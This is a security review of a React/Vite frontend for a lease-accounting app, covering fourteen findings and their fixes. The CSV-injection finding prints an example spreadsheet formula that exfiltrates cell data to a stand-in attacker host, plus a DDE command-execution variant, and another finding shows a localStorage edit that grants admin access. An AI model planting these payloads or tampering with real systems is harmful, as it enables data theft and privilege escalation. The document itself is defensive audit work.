# Security Review — Frontend (React + Vite)

**Date:** 2026-08-15
**Scope:** `Frontend/` — React 19, Vite 8, TypeScript, React Router 7, SignalR client, Tailwind
**Branch reviewed:** `value-to-sqft-visualization` @ `b920557`
**Method:** Manual source review (static). No dynamic testing, no dependency CVE scan.
**Companion document:** [SECURITY_REVIEW.md](SECURITY_REVIEW.md) — backend/API review. Findings prefixed `C-`/`H-`/`M-`/`L-` below refer to that document.

---

## Summary

| Severity | Count |
|---|---|
| High | 4 |
| Medium | 5 |
| Low | 5 |
| **Total** | **14** |

**Headline:** the frontend is the *only* place authorization is enforced in this system, and it enforces it from a value the user can edit in DevTools. Separately, all five CSV export paths are vulnerable to spreadsheet formula injection, and the JWT is transmitted in a URL query string to the SignalR hub.

React's default escaping is intact throughout — no `dangerouslySetInnerHTML`, no `innerHTML`, no `eval`, no `document.write` anywhere in `src/`. The classic frontend XSS surface is clean. The problems here are architectural: where trust is placed, where the token lives, and what happens to exported data.

---

## High

### F-1 — Authorization is enforced only in the browser, from tamperable state
**Files:** [role-gate.tsx:12-21](Frontend/src/components/auth/role-gate.tsx#L12-L21), [protected-route.tsx:33-39](Frontend/src/components/auth/protected-route.tsx#L33-L39), [auth-provider.tsx:29-43](Frontend/src/contexts/auth/auth-provider.tsx#L29-L43)

Every access decision in the app resolves to this:

```tsx
const role = user.role as UserRole
if (allowedRoles.includes(role)) return <>{children}</>
```

…where `user` comes from `JSON.parse(localStorage.getItem("user"))`. Two consequences:

1. **Trivial UI unlock.** `localStorage.user = JSON.stringify({userId:3, role:"admin", fullName:"x"})`, refresh, and the admin routes (`/user-management`, `/approval-center`) plus every `RoleGate`-hidden edit and delete button render. Because the backend does not enforce roles on the corresponding endpoints (backend **C-2**), the requests those buttons fire will *succeed*.
2. **Authentication itself is a string check.** `isAuthenticated: Boolean(accessToken)` ([auth-provider.tsx:108](Frontend/src/contexts/auth/auth-provider.tsx#L108)) — setting `localStorage.accessToken = "anything"` satisfies `ProtectedRoute` and renders the full application shell. API calls fail with 401, but the layout, navigation, route structure, and every page's static content are exposed.

The permission matrix in [data/users.ts:37-68](Frontend/src/data/users.ts#L37-L68) documents the intended model clearly — auditors read, data entry writes, admins delete. None of it is enforced anywhere it can't be edited by the person it constrains.

**Impact:** Privilege escalation, in combination with backend C-2.

**Fix:** This is fundamentally a backend fix (see C-2 — add `[Authorize(Roles = ...)]` server-side). On the frontend: keep `RoleGate` as pure UX, and derive role from a server response rather than persisted `localStorage`, so a tampered value can't survive a page load. Never treat the client's copy of the role as authoritative — and don't add client-side "integrity checks" on it either, since anything the client can verify the client can also forge.

---

### F-2 — Access token persisted in `localStorage`
**Files:** [client.ts:37](Frontend/src/api/client.ts#L37), [client.ts:107-108](Frontend/src/api/client.ts#L107-L108), [auth-provider.tsx:49-50](Frontend/src/contexts/auth/auth-provider.tsx#L49-L50), [lease-documents.api.ts:43](Frontend/src/api/lease-documents.api.ts#L43), [lease-documents.api.ts:71](Frontend/src/api/lease-documents.api.ts#L71), [notification-provider.tsx:130](Frontend/src/contexts/notification/notification-provider.tsx#L130)

The backend already issues `accessToken` and `refreshToken` as `HttpOnly` cookies ([AuthController.cs:104-130](Backend/IFRS/controllers/AuthController.cs#L104-L130)), and every `fetch` in this codebase already passes `credentials: "include"`. The cookies alone would authenticate every request.

Despite that, the token is also read out of the login response body and written to `localStorage`, then attached manually as a `Bearer` header in six separate places. This discards the XSS protection the HttpOnly cookie was providing, in exchange for nothing.

`localStorage` is readable by any script running on the origin — an XSS bug, a compromised npm dependency, a malicious browser extension. It also has no expiry: the token sits on disk until explicitly removed, surviving browser restarts.

**Impact:** Any script-execution flaw anywhere in the app or its dependency tree escalates directly to full session theft.

**Fix:** Stop returning the token in the response body (backend change), delete all `localStorage.getItem("accessToken")` reads, and rely on the cookie. This also simplifies the three separate ad-hoc fetch wrappers currently duplicating the header logic.

---

### F-3 — CSV formula injection in all export paths
**Files:**
- [lease-indenture-summary-report.tsx:699-706](Frontend/src/components/ifrs16-reporting/lease-indenture-summary-report.tsx#L699-L706)
- [monthly-rent-pay-schedule-report.tsx:538-545](Frontend/src/components/ifrs16-reporting/monthly-rent-pay-schedule-report.tsx#L538-L545)
- [lease-liability-schedule-report.tsx:382-385](Frontend/src/components/ifrs16-reporting/lease-liability-schedule-report.tsx#L382-L385)
- [rou-asset-amortisation-schedule-report.tsx:536-539](Frontend/src/components/ifrs16-reporting/rou-asset-amortisation-schedule-report.tsx#L536-L539)
- [payment-schedule-page.tsx:815-818](Frontend/src/pages/payment-schedule-page.tsx#L815-L818)

All five export helpers are identical in effect:

```ts
function toCsvCell(value: unknown) {
  if (value === null || value === undefined) return ""
  return `"${String(value).replace(/"/g, '""')}"`
}
```

This is correct RFC 4180 quoting — it prevents *CSV structure* breakage. It does nothing about *formula* interpretation. Excel, LibreOffice Calc, and Google Sheets evaluate any cell whose content begins with `=`, `+`, `-`, `@`, or the control characters `\t` / `\r`, and they do so **even when the value is wrapped in double quotes**.

The exported columns include free-text fields that any user with write access controls: `remarks`, `leasePropertyAddress`, `lessorFullName`, `bankName`, `nic`, `branchName`. The export UI explicitly advertises the output as "Excel-compatible" ([lease-indenture-summary-report.tsx:286](Frontend/src/components/ifrs16-reporting/lease-indenture-summary-report.tsx#L286)), so opening in Excel is the expected workflow.

**Attack:** A `data_entry` user (or anyone at all, given C-2) sets a lease's Remarks field to:

```
=HYPERLINK("https://attacker.example/x?d="&CONCATENATE(A1:H1),"Refresh data")
```

A finance user exports the IFRS-16 summary, opens it in Excel, clicks the innocuous-looking link, and lessor banking data is exfiltrated via the URL. The `=cmd|'/c calc'!A0` DDE variant additionally attempts command execution, though modern Excel prompts before honouring it.

This is a stored injection: the payload is planted once and fires later, in a different user's desktop application, outside the browser sandbox entirely.

**Fix:** Prefix any cell whose first character is `=`, `+`, `-`, `@`, tab, or carriage return with a single quote (`'`), or wrap as `="<value>"`. Factor the five duplicated `toCsvCell`/`escapeCsvValue` implementations into one shared, tested utility in `src/lib/`:

```ts
const FORMULA_TRIGGERS = /^[=+\-@\t\r]/
export function toCsvCell(value: unknown) {
  if (value === null || value === undefined) return ""
  let s = String(value)
  if (FORMULA_TRIGGERS.test(s)) s = `'${s}`
  return `"${s.replace(/"/g, '""')}"`
}
```

---

### F-4 — JWT transmitted in URL query string to the SignalR hub
**Files:** [notification-provider.tsx:128-134](Frontend/src/contexts/notification/notification-provider.tsx#L128-L134), backend counterpart [Program.cs:81-94](Backend/IFRS/Program.cs#L81-L94)

```ts
.withUrl(notificationsHubUrl, {
  accessTokenFactory: () => localStorage.getItem("accessToken") ?? "",
})
```

The `@microsoft/signalr` client cannot set custom headers on WebSocket or Server-Sent Events transports — browsers don't permit it. So for those transports it appends the token to the URL as `?access_token=<jwt>`, which is exactly why the backend has a matching handler reading `context.Request.Query["access_token"]`.

Tokens in URLs leak in ways headers do not:

- Web server and reverse-proxy access logs record the full request line, typically in plaintext, often shipped to a central log aggregator with far broader read access than the application itself.
- Browser history retains the URL.
- Any `Referer` header generated from that context carries it.
- APM and error-tracking tools capture request URLs by default.

The token grants full API access for its 15-minute lifetime — and given the committed signing key (backend **C-1**), leaked tokens are the lesser concern today, but this remains an independent exposure path.

**Fix:** Configure the connection to prefer `WebSockets` with a cookie-based handshake — the HttpOnly `accessToken` cookie is already sent automatically on the SignalR negotiate and WebSocket upgrade requests for same-site/CORS-credentialed connections, so `accessTokenFactory` can be dropped entirely once F-2 is addressed. If the query-string path must remain, ensure the reverse proxy scrubs `access_token` from logged URLs, and shorten hub-token lifetime.

---

## Medium

### F-5 — Session state is module-global and never torn down on logout
**File:** [notification-provider.tsx:46-50](Frontend/src/contexts/notification/notification-provider.tsx#L46-L50), [:216-230](Frontend/src/contexts/notification/notification-provider.tsx#L216-L230)

```ts
let snapshot = initialSnapshot
const subscribers = new Set<() => void>()
let connection: signalR.HubConnection | null = null
```

These live at module scope, outside React's lifecycle. The provider's `useEffect` cleanup removes the subscriber but never resets `snapshot` and never calls `connection.stop()`.

On logout, `clearSession()` ([auth-provider.tsx:53-58](Frontend/src/contexts/auth/auth-provider.tsx#L53-L58)) clears `localStorage` — and nothing else. Consequences on a shared workstation:

- The previous user's notification content remains in `snapshot`. Because `AppLayout` mounts `NotificationsProvider` and the module was never re-evaluated (no full page reload occurs — `navigate("/login")` is a client-side transition), the next user who signs in sees the **previous user's notifications** rendered in the bell menu and notifications page until hydration replaces them.
- The SignalR connection is never stopped. It stays open with `withAutomaticReconnect()`, holding the old user's session on the hub.

**Fix:** Export a teardown (`resetNotificationState()`) that stops the connection and resets `snapshot`, and call it from `clearSession()`. Better: move this state into React context/`useSyncExternalStore` keyed on user ID so it unmounts naturally, rather than module globals that outlive the session.

---

### F-6 — Logout does not fully terminate the session
**Files:** [auth-provider.tsx:84-90](Frontend/src/contexts/auth/auth-provider.tsx#L84-L90), [client.ts:112-116](Frontend/src/api/client.ts#L112-L116)

`signOut()` calls the API then clears local state — correct. But `clearStoredSession()` in `client.ts`, invoked whenever a token refresh fails, only clears `localStorage` and never notifies the server. The refresh token cookie remains valid server-side for its full 8 hours (backend **M-4**).

So a session that ends via refresh failure, tab close, or any path other than the explicit logout button leaves a live refresh token behind. Combined with F-2 (token on disk in `localStorage`), a shared or stolen machine yields a resumable session.

**Fix:** Have `clearStoredSession()` fire a best-effort `POST /api/auth/logout`. Server-side, shorten refresh token lifetime and implement the revocation work in backend M-4.

---

### F-7 — No idle timeout; sessions renew indefinitely
**File:** [client.ts:50-57](Frontend/src/api/client.ts#L50-L57)

`apiRequest` transparently refreshes on any 401 and retries. There is no inactivity timer, no absolute session cap, and no re-authentication prompt. An authenticated tab left open on an unattended workstation stays usable for as long as the refresh token chain continues — and each refresh issues a fresh 8-hour refresh token ([AuthService.cs:191](Backend/IFRS/services/AuthService.cs#L191)), so the chain never naturally terminates while the tab is active.

For a system holding lease liabilities and lessor banking details, an idle timeout is a standard control and likely an audit expectation.

**Fix:** Add an idle timer (e.g. 15–30 min) that clears the session and redirects to `/login`, plus an absolute session lifetime after which re-authentication is required regardless of activity.

---

### F-8 — No Content Security Policy or related browser protections
**File:** [index.html](Frontend/index.html), [vite.config.ts](Frontend/vite.config.ts)

No CSP is defined — neither as a `<meta http-equiv="Content-Security-Policy">` tag nor (per backend **M-3**) as a response header. Also absent: `Referrer-Policy`, and any `Permissions-Policy`.

CSP is the defence-in-depth layer that limits the blast radius of an XSS or a compromised dependency. Without it, injected script can exfiltrate to any origin — which matters a great deal given F-2 puts the session token in `localStorage`.

Note that Leaflet (`react-leaflet`, used by the value-per-sqft visualization) loads map tiles from a third-party tile server, so a CSP will need an explicit `img-src` allowance for that host — worth designing in rather than discovering after the fact.

**Fix:** Define a CSP. Serve it as a header from whatever hosts the built assets (preferred), with a `<meta>` tag as fallback. Start report-only to catch breakage, then enforce.

---

### F-9 — `shadcn` CLI shipped as a runtime dependency
**File:** [package.json:26](Frontend/package.json#L26)

```json
"dependencies": { ..., "shadcn": "^4.7.0", ... }
```

`shadcn` is a scaffolding CLI — it generates component source into your repo and has no runtime role. Listing it under `dependencies` rather than `devDependencies` pulls it and its entire transitive tree into production installs, expanding the supply-chain surface (a CLI tool's dependency tree is large and includes filesystem and network utilities) for zero benefit. It also gets installed on any production/CI deploy using `npm ci --omit=dev`.

**Fix:** Move to `devDependencies`. While there: `Frontend/.gitignore` does not ignore `.env` (only `*.local`) — `.env` happens to be untracked today, but that's luck rather than configuration.

---

## Low

### F-10 — No password reset flow
[signin-form.tsx:89-91](Frontend/src/components/auth/signin-form.tsx#L89-L91) — the "Forgot password?" button is a dead control with no `onClick`. Users who suspect their password is compromised cannot rotate it without an administrator, which in practice means compromised credentials stay live longer. Self-service change *is* available post-login via `PUT /api/users/profile`, so this is only about the locked-out case. **Fix:** implement a reset flow (with rate limiting and single-use, time-boxed tokens) or remove the button so it doesn't imply a capability that doesn't exist.

### F-11 — Raw API error messages surfaced to users
[signin-form.tsx:32-37](Frontend/src/components/auth/signin-form.tsx#L32-L37), [client.ts:119-126](Frontend/src/api/client.ts#L119-L126) — server error strings are piped straight into toasts and inline error panels. React escapes them, so this is not XSS. But it does mean any backend detail that leaks into a `message` field reaches the end user verbatim. The login path is correctly generic today (`"Invalid email or password."` — no user enumeration). **Fix:** map errors to user-facing copy at the client boundary rather than displaying server text directly; keep the current generic auth failure message.

### F-12 — Three duplicated fetch wrappers with divergent behaviour
[client.ts:34](Frontend/src/api/client.ts#L34) `apiRequest`, [lease-documents.api.ts:70](Frontend/src/api/lease-documents.api.ts#L70) `fetchJson`, and the inline fetch at [lease-documents.api.ts:44](Frontend/src/api/lease-documents.api.ts#L44) each attach auth independently. Only `apiRequest` implements 401-refresh-retry — so a document upload or download that hits an expired token fails outright instead of refreshing. Divergent security-relevant code paths reliably drift further apart. **Fix:** consolidate into one client that handles auth, refresh, and error normalization once.

### F-13 — Sensitive data reachable in browser-cached exports and blob URLs
The report exports write lessor NIC and bank account numbers to files in the user's Downloads folder ([lease-indenture-summary-report.tsx:243-244](Frontend/src/components/ifrs16-reporting/lease-indenture-summary-report.tsx#L243-L244)). This is inherent to the feature, but there's no user-facing indication that the file contains regulated PII. `URL.revokeObjectURL` is called correctly in all five export paths (no blob leak). **Fix:** consider a confirmation step noting the file's sensitivity, and log export events server-side for audit.

### F-14 — Frontend has no dependency vulnerability gate
[.github/workflows/dotnet-tests.yml:34-52](.github/workflows/dotnet-tests.yml#L34-L52) — the `frontend-test` job runs `npm ci` and `npm test` with no `npm audit`. A committed `package-lock.json` is present (good — installs are reproducible), but nothing checks it against advisories. **Fix:** add `npm audit --audit-level=high` as a failing step; enable Dependabot for the `npm` ecosystem.

---

## Verified clean

- **XSS sinks** — no `dangerouslySetInnerHTML`, `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `eval`, `new Function`, or `document.write` anywhere in `src/`. All dynamic content flows through JSX text interpolation, which React escapes.
- **`javascript:` URL injection** — no user-controlled values reach `href`/`src` attributes. The only dynamic `href` assignments are `URL.createObjectURL` blob URLs in the export paths.
- **Open redirect** — `ProtectedRoute` redirects only to hardcoded paths (`/login`, `/dashboard`); the `state.from` location is captured but never used as a redirect target.
- **`window.open` / `target="_blank"`** — not used, so no `rel="noopener"` reverse-tabnabbing exposure.
- **`postMessage` / `document.cookie`** — no direct usage; no cross-frame messaging surface.
- **Blob URL hygiene** — `revokeObjectURL` is called on every code path that creates one.
- **Secrets in bundle** — only `VITE_API_BASE_URL` is read from the environment; no keys or credentials are baked into client code. (`Frontend/.env` is untracked; only `.env.example` is committed.)
- **Source maps** — Vite does not emit them for production builds by default, and no `build.sourcemap` override is set.
- **Hardcoded users** — [data/users.ts](Frontend/src/data/users.ts) contains sample names and emails for UI display, but no credentials.

---

## TODO

### Immediate

- [ ] **F-1** Treat client-side role checks as UX only — the real fix is backend **C-2** (`[Authorize(Roles = ...)]` on every mutating endpoint)
- [ ] **F-3** Write one shared `toCsvCell` utility that neutralizes leading `=`, `+`, `-`, `@`, `\t`, `\r`
- [ ] **F-3** Replace all five duplicated CSV escape implementations with it; add unit tests covering each trigger character
- [ ] **F-2** Remove `localStorage` token storage; rely on the existing HttpOnly cookie (requires the backend to stop returning the token in the response body)

### Short term

- [ ] **F-4** Drop `accessTokenFactory` and let the SignalR handshake use the auth cookie; if query-string tokens must stay, scrub `access_token` from proxy/access logs
- [ ] **F-5** Add `resetNotificationState()` — stop the SignalR connection and clear `snapshot` — and call it from `clearSession()`
- [ ] **F-5** Move notification state out of module globals into React-managed state keyed on user
- [ ] **F-6** Fire a best-effort `POST /api/auth/logout` from `clearStoredSession()`
- [ ] **F-7** Add an idle timeout (15–30 min) and an absolute session cap
- [ ] **F-8** Define a CSP (report-only first, then enforce); include the Leaflet tile host in `img-src`
- [ ] **F-9** Move `shadcn` to `devDependencies`
- [ ] **F-9** Add `.env` to `Frontend/.gitignore`

### Medium term

- [ ] **F-10** Implement a password reset flow, or remove the non-functional "Forgot password?" control
- [ ] **F-11** Map API errors to user-facing copy at the client boundary
- [ ] **F-12** Consolidate the three fetch wrappers into one client handling auth, refresh, and errors
- [ ] **F-13** Add an export-sensitivity confirmation; log export events server-side
- [ ] **F-14** Add `npm audit --audit-level=high` to the `frontend-test` CI job
- [ ] **F-14** Enable Dependabot for the npm ecosystem

---

## Caveats

Static review only. Not covered: dependency CVE scanning against live advisory data (F-14 is a process gap, not a confirmed vulnerable package), runtime/DOM testing of the built bundle, the deployed hosting configuration and its response headers, and third-party tile-server behaviour for the Leaflet map. Findings F-1 and F-2 overlap with backend findings C-2 and H-2 respectively and are counted in both documents — they are single issues with a component on each side of the wire, not duplicates to be fixed twice.
